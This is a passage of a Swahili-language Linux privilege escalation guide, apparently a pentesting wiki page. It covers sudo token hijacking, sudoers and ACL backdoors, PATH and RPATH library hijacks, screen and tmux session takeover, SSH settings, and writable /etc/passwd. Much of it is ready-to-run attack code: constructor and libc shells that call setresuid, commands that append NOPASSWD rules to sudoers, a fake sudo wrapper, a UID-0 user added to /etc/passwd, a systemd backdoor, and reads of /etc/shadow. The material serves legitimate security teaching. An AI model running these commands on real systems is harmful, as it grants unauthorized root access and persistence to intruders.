#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

Ukipata hitilafu kama vile

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

hiyo inamaanisha kuwa maktaba uliyotengeneza inahitaji kuwa na chaguo la kukokotoa linaloitwa `a_function_name`.

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) ni orodha iliyopangwa ya programu za Unix ambazo mshambuliaji anaweza kutumia vibaya ili kukwepa vizuizi vya usalama vya ndani. [**GTFOArgs**](https://gtfoargs.github.io/) ni sawa, lakini kwa hali ambazo unaweza **kuingiza hoja pekee** kwenye amri.

Mradi huu hukusanya utendaji halali wa programu za Unix unaoweza kutumiwa vibaya ili kujinasua kutoka kwenye makasha yenye vizuizi, kupandisha au kudumisha haki zilizoinuliwa, kuhamisha faili, kuanzisha makasha yanayopokea na kurejesha miunganisho, na kurahisisha kazi nyingine za baada ya unyonyaji.

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

Ikiwa unaweza kufikia `sudo -l`, unaweza kutumia zana ya [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) kuangalia ikiwa inaweza kupata njia ya kutumia vibaya sheria yoyote ya sudo.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Kutumia tena tokeni za Sudo

Katika hali ambapo una **ufikiaji wa sudo** lakini huna nenosiri, unaweza kupandisha haki kwa **kusubiri amri ya sudo itekelezwe kisha kuteka nyara tokeni ya kipindi**.<sup>[[18]](#references)</sup>

Mahitaji ya kupandisha ruhusa:

- Tayari una shell kama mtumiaji "_sampleuser_"
- "_sampleuser_" ametumia **`sudo`** kutekeleza kitu ndani ya **dakika 15 zilizopita** (kwa chaguo-msingi, huo ndio muda wa tokeni ya sudo inayoturuhusu kutumia `sudo` bila kuingiza nenosiri lolote)
- `cat /proc/sys/kernel/yama/ptrace_scope` ni 0
- `gdb` inapatikana (unaweza kuipakia)

(Unaweza kuwezesha `ptrace_scope` kwa muda kwa kutumia `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` au kuibadilisha kabisa `/etc/sysctl.d/10-ptrace.conf` na kuweka `kernel.yama.ptrace_scope = 0`)

Mahitaji haya yote yakitimia, **unaweza kupandisha ruhusa kwa kutumia:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- **Unyonyaji wa kwanza** (`exploit.sh`) utaunda programu-tendaji `activate_sudo_token` ndani ya _/tmp_. Unaweza kuitumia **kuwasha tokeni ya sudo katika kipindi chako** (hutapata shell ya root moja kwa moja; tekeleza `sudo su`):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- **Unyonyaji wa pili** (`exploit_v2.sh`) utaunda shell ya sh ndani ya _/tmp_ **inayomilikiwa na root na yenye setuid**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- **Unyonyaji wa tatu** (`exploit_v3.sh`) **utaunda faili la sudoers** linalofanya **tokeni za sudo zidumu milele na kuruhusu watumiaji wote kutumia sudo**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<Jina la mtumiaji>

Ikiwa una **ruhusa za kuandika** kwenye folda au faili zozote zilizoundwa ndani yake, unaweza kutumia programu-tendaji [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) ili **kuunda tokeni ya sudo kwa mtumiaji na PID**.\
Kwa mfano, ikiwa unaweza kubadilisha faili _/var/run/sudo/ts/sampleuser_ na una shell kama mtumiaji huyo yenye PID 1234, unaweza **kupata ruhusa za sudo** bila kuhitaji kujua nenosiri kwa kufanya:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

Faili `/etc/sudoers` na faili zilizo ndani ya `/etc/sudoers.d` husanidi nani anayeweza kutumia `sudo` na jinsi ya kuitumia. **Kwa chaguo-msingi, faili hizi zinaweza kusomwa tu na mtumiaji root na kundi root**.\
**Ikiwa** unaweza **kusoma** faili hii, unaweza **kupata taarifa fulani za kuvutia**; na ikiwa unaweza **kuandika** faili yoyote, utaweza **kupandisha ruhusa**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

Ukiweza kuandika, unaweza kutumia vibaya ruhusa hii

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Njia nyingine ya kutumia vibaya ruhusa hizi:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

Kuna njia mbadala za programu-tendaji ya `sudo`, kama vile `doas` ya OpenBSD; kumbuka kuangalia usanidi wake katika `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

Ikiwa `doas` inaruhusu kihariri au kitafsiri, angalia njia za kukwepa vizuizi kama za GTFOBins:

```bash
doas vim
:!/bin/sh
```

Kanuni ya `doas` yenye uwezo wa root kwa `dstat` ya awali iliyotegemea Python pia inafaa kuchunguzwa kwa njia ya programu-jalizi. [Mwongozo](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) na [msimbo chanzo](https://github.com/dstat-real/dstat/blob/master/dstat) wake vinaorodhesha `/usr/share/dstat/` na `/usr/local/share/dstat/` miongoni mwa maeneo ya programu-jalizi za `dstat_*.py`. Ikiwa mtumiaji wa sasa anaweza kuandika na kutafuta katika eneo linalotumiwa kweli na toleo lililosakinishwa, programu-jalizi iliyochaguliwa inaweza kuendeshwa kwa utambulisho wa RunAs wa `doas`. Thibitisha kanuni inayotumika, utafutaji wa programu-jalizi katika toleo hilo, ruhusa za saraka na saraka mama au ACL, na iwapo mwitaji anaweza kuchagua programu-jalizi; kanuni ya `dstat` au saraka inayoweza kuandikika pekee ni kidokezo tu. Utekelezaji mwingine wa `dstat` unaweza kutumia mifumo tofauti ya programu-jalizi. Kagua metadata bila kupakia programu-jalizi.

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Kutekwa kwa Sudo

Ikiwa unajua kwamba **mtumiaji kwa kawaida huunganisha kwenye mashine na kutumia `sudo`** ili kuongeza mapendeleo, na umepata ganda katika muktadha wa mtumiaji huyo, unaweza **kuunda kitekelezi kipya cha sudo** kitakachoendesha msimbo wako kama root na kisha amri ya mtumiaji. Kisha, **rekebisha $PATH** ya muktadha wa mtumiaji (kwa mfano, kwa kuongeza njia mpya katika .bash_profile) ili mtumiaji anapoendesha sudo, kitekelezi chako cha sudo kiendeshwe.

Kumbuka kwamba ikiwa mtumiaji anatumia ganda tofauti (si bash), utahitaji kurekebisha faili nyingine ili kuongeza njia mpya. Kwa mfano, [sudo-piggyback](https://github.com/APTy/sudo-piggyback) hurekebisha `~/.bashrc`, `~/.zshrc`, `~/.bash_profile`. Unaweza kupata mfano mwingine katika [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

Au endesha kitu kama hiki:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Maktaba Shirikiwa

### ld.so

Faili `/etc/ld.so.conf` huonyesha **maeneo ya faili za usanidi zinazopakiwa**. Kwa kawaida, faili hii huwa na njia ifuatayo: `include /etc/ld.so.conf.d/*.conf`

Hii inamaanisha kwamba faili za usanidi kutoka `/etc/ld.so.conf.d/*.conf` zitasomwa. Faili hizi za usanidi **huelekeza kwenye folda nyingine** ambamo **maktaba** **zitatafutwa** . Kwa mfano, maudhui ya `/etc/ld.so.conf.d/libc.conf` ni `/usr/local/lib`. **Hii inamaanisha kwamba mfumo utatafuta maktaba ndani ya `/usr/local/lib`**.

Ikiwa kwa sababu fulani **mtumiaji ana ruhusa za kuandika** katika njia yoyote iliyoonyeshwa: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, faili yoyote ndani ya `/etc/ld.so.conf.d/` au folda yoyote iliyotajwa ndani ya faili ya usanidi katika `/etc/ld.so.conf.d/*.conf`, anaweza kuongeza mapendeleo.\
Tazama **jinsi ya kutumia vibaya usanidi huu usio sahihi** kwenye ukurasa ufuatao:


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

Kwa kunakili maktaba ndani ya `/var/tmp/flag15/`, programu itaitumia kutoka eneo hilo kama ilivyoainishwa katika kigezo cha `RPATH`.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Kisha unda maktaba hasidi katika `/var/tmp` kwa kutumia `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Uwezo

Uwezo wa Linux hutoa **sehemu ndogo ya mapendeleo ya root yanayopatikana kwa mchakato**. Hili kwa ufanisi hugawanya **mapendeleo ya root katika vitengo vidogo na tofauti**. Kisha kila kimoja kati ya vitengo hivi kinaweza kupewa michakato kivyake. Kwa njia hii, seti kamili ya mapendeleo hupunguzwa, na hivyo kupunguza hatari za kutumiwa vibaya.\
Soma ukurasa ufuatao ili **ujifunze zaidi kuhusu uwezo na jinsi ya kuutumia vibaya**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Ruhusa za saraka

Katika saraka, **biti ya "utekelezaji"** inamaanisha kuwa mtumiaji husika anaweza "**cd**" kuingia kwenye folda.\
Biti ya **"kusoma"** inamaanisha kuwa mtumiaji anaweza **kuorodhesha** **faili**, na biti ya **"kuandika"** inamaanisha mtumiaji anaweza **kufuta** na **kuunda** **faili** mpya.

## <span class="translation-source-anchor" id="acls"></span>ACL

Orodha za Udhibiti wa Ufikiaji (ACL) ni safu ya pili ya ruhusa za hiari, zenye uwezo wa **kubatilisha ruhusa za jadi za ugo/rwx**. Ruhusa hizi huongeza udhibiti wa ufikiaji wa faili au saraka kwa kuruhusu au kukataa haki za watumiaji mahususi ambao si wamiliki wala washiriki wa kikundi. Kiwango hiki cha **ufafanuzi wa kina huhakikisha usimamizi sahihi zaidi wa ufikiaji**. Maelezo zaidi yanapatikana [**hapa**](https://linuxconfig.org/how-to-manage-acls-on-linux).<sup>[[19]](#references)</sup>

**Mpe** mtumiaji "kali" ruhusa za kusoma na kuandika faili:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**Pata** faili zenye ACL mahususi kutoka kwenye mfumo:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>Mlango wa nyuma wa ACL uliofichwa katika faili za ziada za sudoers

Usanidi usio sahihi unaotokea mara nyingi ni faili inayomilikiwa na root katika `/etc/sudoers.d/` yenye hali ya `440` ambayo bado inampa mtumiaji asiye na mapendeleo ya juu ufikiaji wa kuandika kupitia ACL.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

Ukiona kitu kama `user:alice:rw-`, mtumiaji anaweza kuongeza kanuni ya sudo licha ya biti za hali zenye vizuizi:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

Hii ni njia ya ACL yenye athari kubwa ya kudumisha ufikiaji/kuinua mapendeleo, kwa sababu ni rahisi kuikosa katika ukaguzi unaotegemea `ls -l` pekee.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>Vikao vya shell vilivyo wazi

Ufikiaji wa GNU Screen kati ya watumiaji hutegemea **usanidi na ACL ya kipindi kinachoendeshwa**, si toleo lake pekee. [Nyaraka za GNU Screen zinaeleza](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) kuwa lazima ijengwe ikiwa na usaidizi wa watumiaji wengi; `multiuser on` na ruhusa ya `acladd` au `aclchg` inayofaa humruhusu mtumiaji mwingine kujiunga. [Kitabu cha mwongozo pia kinahitaji setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html) ili kutafuta vipindi vya watumiaji wengine. Soketi inayoonekana inayomilikiwa na root au faili tekelezi ya SUID `screen` pekee havithibitishi kuwepo kwa shell ya root inayoweza kuunganishwa. Thibitisha kuwa kipindi kinachoendelea kinaruhusu watumiaji wengi, mtumiaji wa sasa ana ruhusa halisi ya kuingiza amri/kutekeleza amri, na shell katika kipindi hicho inaendeshwa chini ya mmiliki mwenye mapendeleo ya juu kabla ya kuichukulia kama njia ya kupandisha mapendeleo.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>Utekaji wa vipindi vya screen

**Orodhesha vipindi vya screen**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![Utekaji wa vipindi vya screen - Mahali pa soketi (baadhi ya mifumo huonyesha moja kama kiungo cha ishara cha nyingine): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Unganisha kwenye kipindi**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>Utekaji wa vipindi vya tmux

Hili lilikuwa tatizo katika **matoleo ya zamani ya tmux**. Sikuweza kuteka kipindi cha tmux (v2.1) kilichoanzishwa na root nikiwa mtumiaji asiye na mapendeleo.

**Orodhesha vipindi vya tmux**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Mahali pa soketi (baadhi ya mifumo huonyesha moja kama kiungo cha ishara cha nyingine) - Utekaji wa vipindi vya tmux: tmux -S /tmp/dev sess ls Orodhesha kwa kutumia soketi hiyo; unaweza kuanzisha kipindi cha tmux kwenye soketi hiyo...](<../../images/image (837).png>)

**Unganisha kwenye kipindi**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Angalia **mashine ya Valentine kutoka HTB** kwa mfano.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>PRNG Inayotabirika ya OpenSSL ya Debian - CVE-2008-0166

Funguo zilizozalishwa kwa matoleo ya OpenSSL yaliyoathirika ya Debian au mifumo yake inayotokana nayo katika kipindi cha kihistoria cha hatari zinaweza kuwa na nasibu inayotabirika; usambazaji wa sasa wa mfumo wa seva pangishi au toleo la OpenSSL lililorekebishwa haviwezi kubainisha jinsi ufunguo wa zamani ulivyozalishwa. Kagua **ufunguo mahususi** ukilinganisha na orodha nyeusi ya kihistoria inayofaa na thibitisha asili yake. Mwongozo wa Debian wa [`ssh-vulnkey`](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) unaeleza jinsi ya kukagua funguo za umma na `authorized_keys`, na [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) inaeleza marekebisho ya OpenSSL. Ingizo katika `authorized_keys` ya akaunti yenye mapendeleo ni kidokezo cha uwezekano wa kupandisha mamlaka iwapo tu ufunguo wake binafsi unaolingana unaweza kurejeshwa na sera ya SSH inayotumika bado inakubali ufunguo huo kwa akaunti hiyo; ufunguo dhaifu wa **seva pangishi** wenyewe si kitambulisho cha kuingia. Badilisha funguo zilizoathiriwa na uondoe idhini zao za zamani.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>SSH: Thamani muhimu za usanidi

- **PasswordAuthentication:** Hubainisha iwapo uthibitishaji kwa nenosiri unaruhusiwa. Chaguo-msingi la OpenSSH ya upstream ni `yes`; usanidi wa usambazaji unaweza kulibadilisha.
- **PubkeyAuthentication:** Hubainisha iwapo uthibitishaji kwa ufunguo wa umma unaruhusiwa. Chaguo-msingi ni `yes`.
- **PermitEmptyPasswords**: Uthibitishaji kwa nenosiri unaporuhusiwa, hubainisha iwapo seva inaruhusu kuingia kwenye akaunti zenye nenosiri tupu. Chaguo-msingi ni `no`.

### <span class="translation-source-anchor" id="login-control-files"></span>Faili za kudhibiti kuingia

Faili hizi huathiri nani anayeweza kuingia na jinsi:

- **`/etc/nologin`**: ikiwa ipo, huzuia kuingia kwa watumiaji wasio root na kuonyesha ujumbe wake.
- **`/etc/securetty`**: huzuia mahali ambapo root inaweza kuingia (orodha ya TTY zinazoruhusiwa).
- **`/etc/motd`**: bango linaloonyeshwa baada ya kuingia (linaweza kufichua maelezo ya mazingira au matengenezo).

### <span class="translation-source-anchor" id="permitrootlogin"></span>RuhusuKuingiaKamaMzizi

Hubainisha kama root inaweza kuingia kwa kutumia ssh. Mpangilio chaguomsingi wa OpenSSH ya awali ni `prohibit-password`; usanidi wa usambazaji unaweza kuubatilisha. Thamani zinazowezekana:

- `yes`: root inaweza kuingia kwa kutumia nenosiri na ufunguo wa faragha
- `without-password` au `prohibit-password`: root inaweza kuingia kwa kutumia ufunguo wa faragha pekee
- `forced-commands-only`: Root inaweza kuingia tu kwa kutumia ufunguo wa faragha na ikiwa chaguo za amri zimebainishwa
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Mamlaka ya cheti cha mtumiaji ya SSH zinazoaminika

`TrustedUserCAKeys` hubainisha funguo za umma ambazo sshd inaziamini kusaini vyeti vya **mtumiaji** . Ikiwa ufunguo wa faragha wa CA unaolingana unaweza kusomwa na mtumiaji mwenye mapendeleo ya chini, kagua ni nani anayeweza kupata cheti na ni wakuu gani wa akaunti kinaweza kutumika kuthibitisha. `AuthorizedPrincipalsFile` au `AuthorizedPrincipalsCommand` zinaweza kuzuia majina yanayokubaliwa; ikiwa hakuna kati ya hivyo kilichosanidiwa, cheti lazima kiwe na jina la akaunti lengwa. `PermitRootLogin prohibit-password` huzuia uthibitishaji wa root kwa nenosiri lakini bado inaweza kuruhusu uthibitishaji kwa cheti. Njia ya ufunguo iliyo wazi pekee haithibitishi ufikiaji: thibitisha jozi ya funguo za umma/faragha, sheria za `Match` zinazotumika, sera ya akaunti, kaulisiri ya ufunguo, ubatilishaji na algoriti za sahihi zinazokubaliwa. Usijumuishe baiti za ufunguo wa faragha katika matokeo ya uorodheshaji. Tazama [mwongozo wa usanidi wa seva ya OpenSSH](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

Ufunguo wa faragha wa CA unaweza pia kutumika **bila kusomeka** na mtumiaji wa sasa ikiwa sheria ya kukabidhi mapendeleo inamruhusu mtumiaji huyo kuendesha bila vizuizi [mtiaji sahihi wa cheti kama vile `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s) chini ya utambulisho wa mmiliki wa ufunguo. Linganisha amri na hoja halisi zinazoruhusiwa na ufikiaji wa akaunti ya mtiaji sahihi kwa ufunguo, CA ya umma inayoaminika na usanidi unaotumika wa sshd, mkuu anayekubaliwa kwa akaunti lengwa, uhalali wa cheti na sera ya kuingia ya akaunti hiyo. Amri ya mtiaji sahihi iliyokabidhiwa au faili ya CA inayoaminika pekee haithibitishi ufikiaji wa akaunti nyingine; usisaini cheti cha majaribio wakati wa uorodheshaji wa kimya.

Kwa njia tofauti ya uaminifu wa CA kwa kila akaunti, tazama [mkanganyiko wa kitenganishi cha mkuu wa cheti cha SSH](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### <span class="translation-source-anchor" id="authorizedkeysfile"></span>FailiYaFunguoZilizoidhinishwa

Hubainisha faili zilizo na funguo za umma zinazoweza kutumika kwa uthibitishaji wa mtumiaji. Inaweza kuwa na tokeni kama `%h`, ambayo itabadilishwa na saraka ya nyumbani. **Unaweza kubainisha njia kamili** (zinazoanza na `/`) au **njia zinazohusiana na saraka ya nyumbani ya mtumiaji**. Kwa mfano:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Usanidi huo utamaanisha kwamba ukijaribu kuingia kwa kutumia ufunguo wa **faragha** wa mtumiaji "**testusername**", ssh italinganisha ufunguo wa umma wa ufunguo wako na ulio katika `/home/testusername/.ssh/authorized_keys` na `/home/testusername/access`

### ForwardAgent/AllowAgentForwarding

Usambazaji wa wakala wa SSH hukuruhusu **kutumia funguo zako za SSH za ndani badala ya kuacha funguo** (zisizo na kaulisiri!) kwenye seva yako. Kwa hiyo, utaweza **kuruka** kupitia ssh **kwenda kwenye seva pangishi** na kutoka hapo **kuruka kwenda nyingine** **kwa kutumia** **ufunguo** ulio kwenye **seva pangishi yako ya awali**.

Unahitaji kuweka chaguo hili katika `$HOME/.ssh.config` hivi:

```
Host example.com
  ForwardAgent yes
```

Kumbuka kwamba ikiwa `Host` ni `*` kila mara mtumiaji anapohamia kwenye mashine tofauti, seva pangishi hiyo itaweza kufikia funguo (jambo ambalo ni suala la usalama).

Faili ya `/etc/ssh_config` inaweza **kubatilisha** **chaguo hizi** na kuruhusu au kukataa usanidi huu.\
Faili ya `/etc/sshd_config` inaweza **kuruhusu** au **kukataa** usambazaji wa ssh-agent kwa kutumia neno kuu `AllowAgentForwarding` (chaguo-msingi ni kuruhusu).

Ukigundua kuwa Usambazaji wa Agent umesanidiwa katika mazingira, soma ukurasa ufuatao kwa kuwa **unaweza kuutumia vibaya ili kuongeza mapendeleo**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>Faili Zinazovutia

### <span class="translation-source-anchor" id="profiles-files"></span>Faili za Profaili

Faili ya `/etc/profile` na faili zilizo ndani ya `/etc/profile.d/` ni **hati zinazoendeshwa mtumiaji anapoanzisha ganda jipya**. Kwa hiyo, ikiwa unaweza **kuandika au kurekebisha mojawapo, unaweza kuongeza mapendeleo**.

```bash
ls -l /etc/profile /etc/profile.d/
```

Ukipata hati yoyote ya profaili isiyo ya kawaida, unapaswa kuikagua ili kupata **maelezo nyeti**.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Faili za Passwd/Shadow

Kulingana na mfumo wa uendeshaji, faili za `/etc/passwd` na `/etc/shadow` zinaweza kuwa na majina tofauti au zikawa na nakala rudufu. Kwa hiyo, inapendekezwa **uzitafute zote** na **uangalie kama unaweza kuzisoma** ili kuona **kama zina heshi** ndani yake:

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

Wakati mwingine unaweza kupata **heshi za nywila** ndani ya faili ya `/etc/passwd` (au faili inayolingana nayo)

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>/etc/passwd Inayoweza Kuandikwa

Kwanza, tengeneza nywila kwa kutumia mojawapo ya amri zifuatazo.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Kisha ongeza mtumiaji `hacker` na uongeze nywila iliyotengenezwa.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Kwa mfano: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Sasa unaweza kutumia amri ya `su` pamoja na `hacker:hacker`

Vinginevyo, unaweza kutumia mistari ifuatayo kuongeza mtumiaji bandia bila nywila.\
ONYO: unaweza kudhoofisha usalama wa sasa wa mashine.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

KUMBUKA: Katika mifumo ya BSD, `/etc/passwd` hupatikana kwenye `/etc/pwd.db` na `/etc/master.passwd`, na pia `/etc/shadow` hubadilishwa jina kuwa `/etc/spwd.db`.

Unapaswa kuangalia kama unaweza **kuandika kwenye baadhi ya faili nyeti**. Kwa mfano, unaweza kuandika kwenye **faili fulani ya usanidi wa huduma**?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

Kwa mfano, ikiwa mashine inaendesha seva ya **tomcat** na unaweza **kurekebisha faili ya usanidi wa huduma ya Tomcat ndani ya /etc/systemd/,** basi unaweza kurekebisha mistari hii:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Mlango wako wa nyuma utaendeshwa wakati mwingine tomcat itakapoanzishwa.

### <span class="translation-source-anchor" id="check-folders"></span>Angalia Folda

Folda zifuatazo zinaweza kuwa na nakala rudufu au taarifa zinazovutia: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (Huenda hutaweza kusoma ya mwisho, lakini jaribu)

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>Faili Zilizo Mahali Pasipo Kawaida/Zinazomilikiwa

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>Faili zilizorekebishwa ndani ya dakika za mwisho

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>Faili za hifadhidata za SQLite

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

Kwa hifadhidata za programu zinazosomeka, kagua majina ya majedwali na safu wima ili kutafuta majina ya watumiaji na heshi za nywila. Kupata heshi, kurejesha nywila yake, na kuthibitisha kuwa imetumika tena kwa akaunti ya ndani ni hatua tofauti; mfuatano wa jumla wa herufi 32 za heksadesimali hautoshi kuhitimisha kuwa ni MD5 au kwamba unaweza kufikia akaunti.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml faili

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

